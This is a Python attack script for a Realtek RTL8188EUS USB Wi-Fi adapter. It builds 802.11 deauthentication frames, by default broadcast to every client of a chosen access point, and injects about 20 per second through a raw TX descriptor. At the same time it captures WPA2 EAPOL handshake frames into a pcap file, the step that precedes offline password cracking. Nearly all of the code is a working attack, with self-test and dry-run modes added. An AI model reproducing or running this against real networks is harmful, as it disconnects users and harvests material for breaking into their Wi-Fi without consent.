#!/usr/bin/env python3
"""Deauth + WPA2 4-way handshake capture over RTL8188EUS / WinUSB.

The MAC-side plumbing (TX descriptor, bulk OUT) is identical to tx_loop.py, so
the only new pieces are:

  * build_deauth()   -- 802.11 deauthentication frame, addr2 = AP (BSSID)
  * build_tx_pkt()   -- prepend the 32-byte 8188E TX descriptor
  * find_eapol()     -- scan a USB RX buffer for an EAPOL-Key frame
  * PcapWriter       -- DLT_IEEE802_11 capture file

usage:
  attack.py --selftest                 # offline, no hardware
  attack.py --dry-run                  # print frames, no hardware
  attack.py --bssid 50:4F:3B:0B:6D:0E --channel 1 --seconds 60
"""
import argparse
import struct
import sys
import threading
import time

BSSID_DEFAULT = "50:4F:3B:0B:6D:0E"
CHANNEL_DEFAULT = 1
BROADCAST = b"\xff" * 6
LLC_EAPOL = b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"


def mac(s):
    return bytes.fromhex(s.replace(":", "").replace("-", ""))


def build_deauth(bssid, sta, reason=7):
    """FC=0x00C0 (mgmt/deauth), no flags, no QoS."""
    return (b"\xc0\x00\x00\x00"
            + sta + bssid + bssid
            + b"\x00\x00"
            + struct.pack("<H", reason))


def build_tx_pkt(frame, qsel=0x12):
    dsc = bytearray(32)
    struct.pack_into("<I", dsc, 0,
                     (1 << 31) | (1 << 27) | (1 << 26) | (1 << 24)
                     | (32 << 16) | len(frame))
    struct.pack_into("<I", dsc, 4, qsel << 8)      # QSLT_MGNT
    struct.pack_into("<I", dsc, 12, 8 << 28)
    struct.pack_into("<I", dsc, 16, 0x180)
    cs = 0
    for i in range(16):
        cs ^= struct.unpack_from("<H", dsc, i * 2)[0]
    struct.pack_into("<I", dsc, 28, cs & 0xFFFF)
    return bytes(dsc) + bytes(frame)


def find_eapol(buf):
    """Return offsets where an EAPOL-Key frame body starts (LLC+SNAP matched)."""
    out = []
    start = 0
    while True:
        i = buf.find(LLC_EAPOL, start)
        if i < 0:
            return out
        out.append(i)
        start = i + 8


class PcapWriter:
    LINKTYPE_IEEE802_11 = 105

    def __init__(self, path):
        self.f = open(path, "wb")
        self.f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0,
                                 65535, self.LINKTYPE_IEEE802_11))

    def write(self, frame):
        ts = time.time()
        self.f.write(struct.pack("<IIII", int(ts), int((ts % 1) * 1e6),
                                 len(frame), len(frame)))
        self.f.write(frame)

    def close(self):
        self.f.close()


def selftest():
    bssid = mac(BSSID_DEFAULT)
    sta = mac("11:22:33:44:55:66")
    f = build_deauth(bssid, sta)
    ok = True

    def check(cond, msg):
        nonlocal ok
        print(("  OK   " if cond else "  FAIL ") + msg)
        ok = ok and cond

    check(len(f) == 26, "deauth length 26 (got %d)" % len(f))
    check(f[0] == 0xC0 and f[1] == 0x00, "FC = 0x00C0 (deauth)")
    check(f[4:10] == sta, "addr1 = STA")
    check(f[10:16] == bssid, "addr2 = BSSID (AP)")
    check(f[16:22] == bssid, "addr3 = BSSID")
    check(struct.unpack_from("<H", f, 24)[0] == 7, "reason = 7 (class3 leave)")

    bc = build_deauth(bssid, BROADCAST, 1)
    check(bc[4:10] == BROADCAST, "broadcast variant addr1")
    check(struct.unpack_from("<H", bc, 24)[0] == 1, "reason = 1 (unspecified)")

    pkt = build_tx_pkt(f)
    check(len(pkt) == 32 + 26, "tx pkt = 32B desc + 26B frame")
    d0 = struct.unpack_from("<I", pkt, 0)[0]
    check(d0 >> 31 == 1, "OWN set")
    check((d0 >> 27) & 1 == 1, "FSG set")
    check((d0 >> 26) & 1 == 1, "LSG set")
    check((d0 >> 16) & 0xFF == 32, "OFFSET = 32")
    check(d0 & 0xFFFF == len(f), "PKTLEN = frame length")
    cs = 0
    for i in range(16):
        cs ^= struct.unpack_from("<H", pkt, i * 2)[0]
    check(cs & 0xFFFF == 0, "descriptor halfword XOR is zero")

    buf = b"\x00" * 40 + LLC_EAPOL + b"\x02\x03"
    check(find_eapol(buf) == [40], "EAPOL LLC/SNAP located at 40")
    check(find_eapol(b"\x00" * 10) == [], "no false positive on empty data")

    print("[%s] attack selftest" % ("PASS" if ok else "FAIL"))
    return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--bssid", default=BSSID_DEFAULT)
    ap.add_argument("--channel", type=int, default=CHANNEL_DEFAULT)
    ap.add_argument("--seconds", type=int, default=60)
    ap.add_argument("--sta", default=None, help="target station (default: broadcast)")
    ap.add_argument("--out", default="capture.pcap")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--dry-run", action="store_true")
    a = ap.parse_args()

    if a.selftest:
        return selftest()

    bssid = mac(a.bssid)
    sta = mac(a.sta) if a.sta else BROADCAST
    frame = build_deauth(bssid, sta)

    print("[*] BSSID %s  channel %d  target %s"
          % (a.bssid, a.channel, a.sta or "broadcast"))
    print("[*] deauth frame: %s" % frame.hex())

    if a.dry_run:
        print("[*] tx packet (%d bytes): %s" % (len(build_tx_pkt(frame)),
                                                build_tx_pkt(frame).hex()))
        return 0

    from winusb_probe import open_device, control, bulk_in, bulk_out, DEVICE_PATH
    dev, err = open_device(DEVICE_PATH)
    if dev is None:
        print("[x] open failed err=%s" % err)
        return 2

    pkt = build_tx_pkt(frame)
    stop = threading.Event()
    sent = [0]

    def injector():
        while not stop.is_set():
            n, e = bulk_out(dev, pkt)
            if n is not None:
                sent[0] += 1
            time.sleep(0.05)          # ~20 deauth/s

    th = threading.Thread(target=injector, daemon=True)
    th.start()

    pc = PcapWriter(a.out)
    hits = 0
    t0 = time.time()
    try:
        while time.time() - t0 < a.seconds:
            data, e = bulk_in(dev, 4096, 0x81, 200)
            if not data:
                continue
            for off in find_eapol(data):
                body = data[max(0, off - 24):]
                pc.write(body)
                hits += 1
                print("[+] EAPOL candidate #%d at +%d" % (hits, off))
    finally:
        stop.set()
        th.join(timeout=2)
        pc.close()

    print("[*] sent %d deauth, captured %d EAPOL, wrote %s"
          % (sent[0], hits, a.out))
    return 0 if hits else 1


if __name__ == "__main__":
    sys.exit(main())